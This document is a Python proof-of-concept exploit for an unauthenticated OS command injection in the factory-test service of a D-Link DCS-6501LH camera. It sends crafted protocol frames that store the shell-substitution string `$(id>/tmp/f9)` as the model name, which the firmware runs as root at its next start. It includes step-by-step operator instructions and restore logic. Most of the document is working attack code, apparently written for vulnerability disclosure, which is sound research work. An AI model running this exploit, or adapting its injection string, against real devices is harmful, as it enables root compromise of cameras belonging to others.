#!/usr/bin/env python3
"""PoC: OS command injection through a stored value of the factory-test service.

D-Link DCS-6501LH, firmware V3.03.02.

The factory-test service of the main application (TCP 8090, no authentication, present only
when the application was started while the camera is in production mode) accepts a "model
name" with command 145 and stores it on the configuration partition.  When the main
application next starts - in production mode or not - it reads that string and runs

    hostname <stored string>-<MAC address>

through the shell as root, with the stored string unquoted.

Default run - the stored value only; nothing remains changed:

    step 0  control   read the stored model BEFORE the state exists: connection refused
    step 1  state     put the camera into production mode and start it        (operator)
    step 2  target    read the stored model, store the marker string, read it back
                      (the camera has accepted it byte for byte), then write the
                      previous value back and read once more                  (script)

--execute - additionally shows the command at the next start (opt-in):

    step 3  effect    leave production mode and restart the camera           (operator)
    step 4  result    the service is gone again; the marker command has run    (script)
    step 5  restore   put the camera into production mode once more; the previous
                      model name is written back                             (operator + script)

The marker string is `$(id>/tmp/f9)` (12 characters): it creates one file in the RAM file
system of the camera that holds the output of `id`.  It changes nothing else.
The stored model name is the only value the script writes, and it is written back.

Usage:
    poc.py <camera-ip> [--port 8090] [--execute] [--yes]

    --execute  keep the marker stored until step 5 and show its execution at the next start
    --yes      do not pause between steps (the camera must already be in production mode
               for step 2 and, with --execute, not in production mode for steps 0 and 4)

Step 1 needs physical access to the camera (SD card) or its configuration:
    a) SD card: create the folder "productmode" in the root of the card and an empty file
       named "productmode.sh" inside it, insert the card; or
    b) configuration: set "Enable = 1" in section "[Production]" of the device configuration.
Then power-cycle the camera.

Should a run with --execute be interrupted after step 2, the marker stays stored.  Remove it
by putting the camera into production mode again and sending command 145 with
{"opt": 1, "CustModel": ""} (step 5 of this script does exactly that).
"""
import socket
import sys
import time

PORT = 8090
MAGIC = b"\x55\xaa"
CMD_MODEL = 145                 # produce_mydlink_customer_model_handle
MARKER = "$(id>/tmp/f9)"        # 12 characters, limit of the field: 16


def frame(cmd, payload=b""):
    head = MAGIC + bytes((0, cmd, len(payload) >> 8, len(payload) & 0xFF)) + payload
    return head + bytes((sum(head) & 0xFF,))


def parse(data):
    if len(data) < 7 or data[:2] != MAGIC:
        return None
    ln = (data[4] << 8) | data[5]
    if len(data) < ln + 7:
        return None
    return data[3], data[ln + 6] == (sum(data[:ln + 6]) & 0xFF), data[6:6 + ln]


def command(ip, port, cmd, payload=b""):
    """Send one frame and return (status, text)."""
    try:
        s = socket.create_connection((ip, port), timeout=8)
    except OSError as exc:
        return "connect failed: %s" % exc.strerror, None
    try:
        s.settimeout(8)
        s.sendall(frame(cmd, payload))
        data = b""
        while len(data) < 4096:
            p = parse(data)
            if p:
                break
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except OSError as exc:
        return "i/o error: %s" % exc.strerror, None
    finally:
        s.close()
    p = parse(data)
    if not p:
        return "no valid reply", data
    return "replied", p[2].decode("latin1")


def read_model(ip, port):
    status, body = command(ip, port, CMD_MODEL, b'{"opt": 0}')
    value = None
    if body is not None:
        start = body.find('"CustModel":"')
        if start >= 0:
            end = body.find('"', start + 13)
            value = body[start + 13:end if end >= 0 else None]
    return status, body, value


def write_model(ip, port, value):
    if len(value) > 16:
        raise ValueError("the field holds at most 16 characters")
    payload = ('{"opt": 1, "CustModel": "%s"}' % value).encode()
    return command(ip, port, CMD_MODEL, payload)


def show(label, status, body):
    print("    %-15s -> %s%s" % (label, status, "" if body is None else " " + body))


def pause(msg):
    print(msg)
    if "--yes" not in sys.argv:
        try:
            input("    press Enter when done ... ")
        except EOFError:
            pass
        print()


def main():
    execute = "--execute" in sys.argv
    args = [a for a in sys.argv[1:] if a not in ("--yes", "--execute")]
    port = PORT
    if "--port" in args:
        i = args.index("--port")
        port = int(args[i + 1])
        del args[i:i + 2]
    if not args:
        print(__doc__)
        return 2
    ip = args[0]

    print("[step 0] control: the service before the state exists")
    status, body, _ = read_model(ip, port)
    show("read", status, body)
    if body is not None:
        print("    (the camera IS in production mode: no control possible in this state)")

    pause("[step 1] state: create productmode/productmode.sh on the camera's SD card\n"
          "           (or [Production] Enable = 1 in its configuration) and power-cycle the camera")
    print("[step 2] target request: read the stored model, then store the marker string")
    time.sleep(1.5)     # the server keeps four client slots and releases them with a delay
    status, body, previous = read_model(ip, port)
    show("read", status, body)
    if body is None:
        print("RESULT: factory-test service not reachable (camera not in production mode)")
        return 1
    restore = previous if previous is not None else ""
    time.sleep(1.5)
    status, body = write_model(ip, port, MARKER)
    show("write", status, body)
    if body is None or '"ret":true' not in body.replace(" ", ""):
        print("RESULT: the marker string was not stored")
        return 1
    time.sleep(1.5)
    status, body, now = read_model(ip, port)
    show("read again", status, body)
    if now != MARKER:
        print("RESULT: the stored value differs from the marker string: %r" % now)
        return 1
    print("    the camera stored %r unfiltered; at its next start the firmware would run" % now)
    print("    as root:  hostname %s-<MAC>" % now)

    if not execute:
        time.sleep(1.5)
        status, body = write_model(ip, port, restore)
        show("restore", status, body)
        time.sleep(1.5)
        status, body, back = read_model(ip, port)
        show("read", status, body)
        print()
        if back == previous:
            print("RESULT: command injection string accepted by the factory-test service without")
            print("        authentication (CWE-78 at the next start of the application).")
            print("        The previous model name %r is stored again; nothing remains changed." % restore)
            print("        Run with --execute to see the command run at the next start.")
            return 0
        print("RESULT: marker accepted, but the previous value was not restored (%r)" % back)
        return 1

    print("    The marker stays stored until step 5.")
    pause("[step 3] effect: remove the SD-card flag (or set Enable = 0), power-cycle the camera\n"
          "           and wait until it has started")
    print("[step 4] result")
    status, body, _ = read_model(ip, port)
    show("read", status, body)
    print("    at this start the firmware ran:  hostname %s-<MAC>" % MARKER)
    print("    i.e. as root:  hostname $(id>/tmp/f9)-<MAC>")
    print("    On the camera's shell (serial console):  cat /tmp/f9")
    print("    expected:  uid=0(root) gid=0(root) groups=0(root)")
    print("    A side effect visible on the LAN: the same string is placed into the command")
    print("    that starts the mydlink discovery responder, so the camera now advertises")
    print("    itself as \"-<last four digits of the MAC>\" with an empty model, instead of")
    print("    \"DCS-6501LH-<last four digits>\" and model=DCS-6501LH.")
    print()
    print("RESULT: stored string executed by the shell at start: see /tmp/f9 on the camera"
          if status.startswith("connect failed")
          else "RESULT: check the camera's console log for the start-up line 'Dev model : %s'" % MARKER)

    print()
    pause("[step 5] restore: put the camera into production mode again (SD-card flag) and\n"
          "           power-cycle it; the previous model name %r is then written back" % restore)
    time.sleep(1.5)
    status, body = write_model(ip, port, restore)
    show("restore", status, body)
    print("    remove the SD-card flag and power-cycle once more to return to normal mode")
    return 0


if __name__ == "__main__":
    sys.exit(main())
